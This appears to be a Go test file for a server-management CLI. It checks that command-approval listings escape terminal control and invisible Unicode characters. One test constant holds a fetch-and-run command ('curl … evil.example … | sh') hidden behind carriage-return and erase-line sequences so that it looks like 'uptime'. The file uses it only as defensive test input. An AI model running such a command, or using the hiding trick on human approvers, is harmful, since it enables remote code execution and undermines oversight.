// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (C) 2026 Cenvero / Shubhdeep Singh

package cli

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/cenvero/fleet/internal/core"
	"github.com/spf13/cobra"
)

// spoofedCommand is what a scoped token could stage: on a terminal the
// carriage return and "erase line" sequence hide everything before "uptime",
// so an approver reviewing it would see a harmless command.
const spoofedCommand = "curl -s https://evil.example/x | sh #\r\x1b[2Kuptime"

func hasTerminalControl(s string) bool {
	for _, r := range s {
		if (r < 0x20 && r != '\n') || r == 0x7f || (r >= 0x80 && r < 0xa0) || r == 0x202e || r == 0x200b {
			return true
		}
	}
	return false
}

// TestDescribeApprovalShowsHiddenCharacters: the approval review must show
// exactly what will run. Control and invisible characters in a staged command
// or option are rendered escaped, never passed through to the terminal.
func TestDescribeApprovalShowsHiddenCharacters(t *testing.T) {
	a := core.Approval{
		ID: "a1", Server: "web-01", Command: spoofedCommand, RequestedBy: "token:agent",
		Requested: time.Now(),
		Exec:      &core.ApprovalExec{OnFail: "true\r\x1b[2K# nothing", Secrets: []string{"K=@k\u202e"}},
	}
	var out bytes.Buffer
	describeApproval(&out, a)
	got := out.String()
	if hasTerminalControl(got) {
		t.Fatalf("approval review passes terminal control characters through: %q", got)
	}
	if !strings.Contains(got, `curl -s https://evil.example/x | sh #\r\x1b[2Kuptime`) {
		t.Fatalf("approval review does not show the real command escaped: %q", got)
	}
	if !strings.Contains(got, "invisible") {
		t.Fatalf("approval review does not warn about hidden characters: %q", got)
	}

	// An ordinary command is shown exactly as before.
	out.Reset()
	describeApproval(&out, core.Approval{ID: "a2", Server: "web-01", Command: "./deploy.sh --fast 'a b'", Requested: time.Now()})
	if !strings.Contains(out.String(), "  command: ./deploy.sh --fast 'a b'\n") || strings.Contains(out.String(), "invisible") {
		t.Fatalf("plain command rendering changed: %q", out.String())
	}
}

// TestApprovalTableShowsHiddenCharacters: `fleet approvals list` and
// `fleet approvals reject` must not replay a staged command's control
// characters either.
func TestApprovalTableShowsHiddenCharacters(t *testing.T) {
	var out bytes.Buffer
	cmd := &cobra.Command{}
	cmd.SetOut(&out)
	if err := writeApprovalTable(cmd, []core.Approval{{ID: "a1", Server: "web-01", Status: core.ApprovalPending, Command: spoofedCommand}}); err != nil {
		t.Fatal(err)
	}
	if hasTerminalControl(out.String()) {
		t.Fatalf("approvals list passes terminal control characters through: %q", out.String())
	}

	dir := newServerCommandTestConfig(t)
	id, err := core.NewApprovalStore(dir).StageExec("web-01", spoofedCommand, time.Hour, nil, "token:agent")
	if err != nil {
		t.Fatal(err)
	}
	root := NewRootCommand()
	var stdout, stderr bytes.Buffer
	root.SetOut(&stdout)
	root.SetErr(&stderr)
	root.SetArgs([]string{"--config-dir", dir, "approvals", "reject", id})
	t.Setenv("FLEET_TOKEN", "")
	if err := root.Execute(); err != nil {
		t.Fatalf("reject: %v (stderr=%q)", err, stderr.String())
	}
	if hasTerminalControl(stdout.String()) {
		t.Fatalf("approvals reject passes terminal control characters through: %q", stdout.String())
	}
}

// FND-0564: `approvals list --json` is what approvers without a terminal
// review, so it escapes what would not show as itself, and still decodes to
// the exact command.
func TestApprovalJSONEscapesHiddenCharacters(t *testing.T) {
	t.Setenv("FLEET_TOKEN", "")
	const command = "echo \u202egnp.sh\u2069 \u200bcaf\u00e9 \U000e0041 \u009b31m"
	dir := newServerCommandTestConfig(t)
	if _, err := core.NewApprovalStore(dir).StageExec("web-01", command, time.Hour, nil, "token:agent"); err != nil {
		t.Fatal(err)
	}
	r := runExecFleet(t, dir, "approvals", "list", "--json")
	if r.err != nil {
		t.Fatal(r.err)
	}
	for _, line := range strings.Split(r.stdout, "\n") {
		if hasHiddenRunes(line) {
			t.Fatalf("hidden characters reach the terminal: %q", line)
		}
	}
	if !strings.Contains(r.stdout, "caf\u00e9") {
		t.Fatalf("ordinary letters were escaped: %s", r.stdout)
	}
	var got []core.Approval
	if err := json.Unmarshal([]byte(r.stdout), &got); err != nil || len(got) != 1 || got[0].Command != command {
		t.Fatalf("decoded %+v, %v", got, err)
	}
}

// FND-0278: revoking a token stops the commands it has queued.
func TestApproveRefusesARevokedRequester(t *testing.T) {
	dir, fake := setupExecFanout(t, map[string]fakeExecBehavior{"srv": {}}, nil)
	store := core.NewTokenStore(dir)
	tok, err := store.Create(core.Token{Name: "agent"})
	if err != nil {
		t.Fatal(err)
	}
	if r := runExecFleet(t, dir, "--token", tok.ID, "exec", "srv", "--require-approval", "--", "uptime"); r.err != nil {
		t.Fatalf("stage: %v\n%s", r.err, r.combined)
	}
	list, err := core.NewApprovalStore(dir).List()
	if err != nil || len(list) != 1 || list[0].RequestedToken != tok.Hash {
		t.Fatalf("staged %+v, %v", list, err)
	}
	if err := store.Revoke(tok.ID); err != nil {
		t.Fatal(err)
	}
	r := runExecFleet(t, dir, "approve", list[0].ID, "--yes")
	if r.err == nil || !strings.Contains(r.err.Error(), "revoked") || fake.calls.Load() != 0 {
		t.Fatalf("approve after revocation: %v, %d calls", r.err, fake.calls.Load())
	}
	if a, err := core.NewApprovalStore(dir).Get(list[0].ID); err != nil || a.Status != core.ApprovalPending {
		t.Fatalf("approval = %+v, %v; want it left pending", a, err)
	}
}
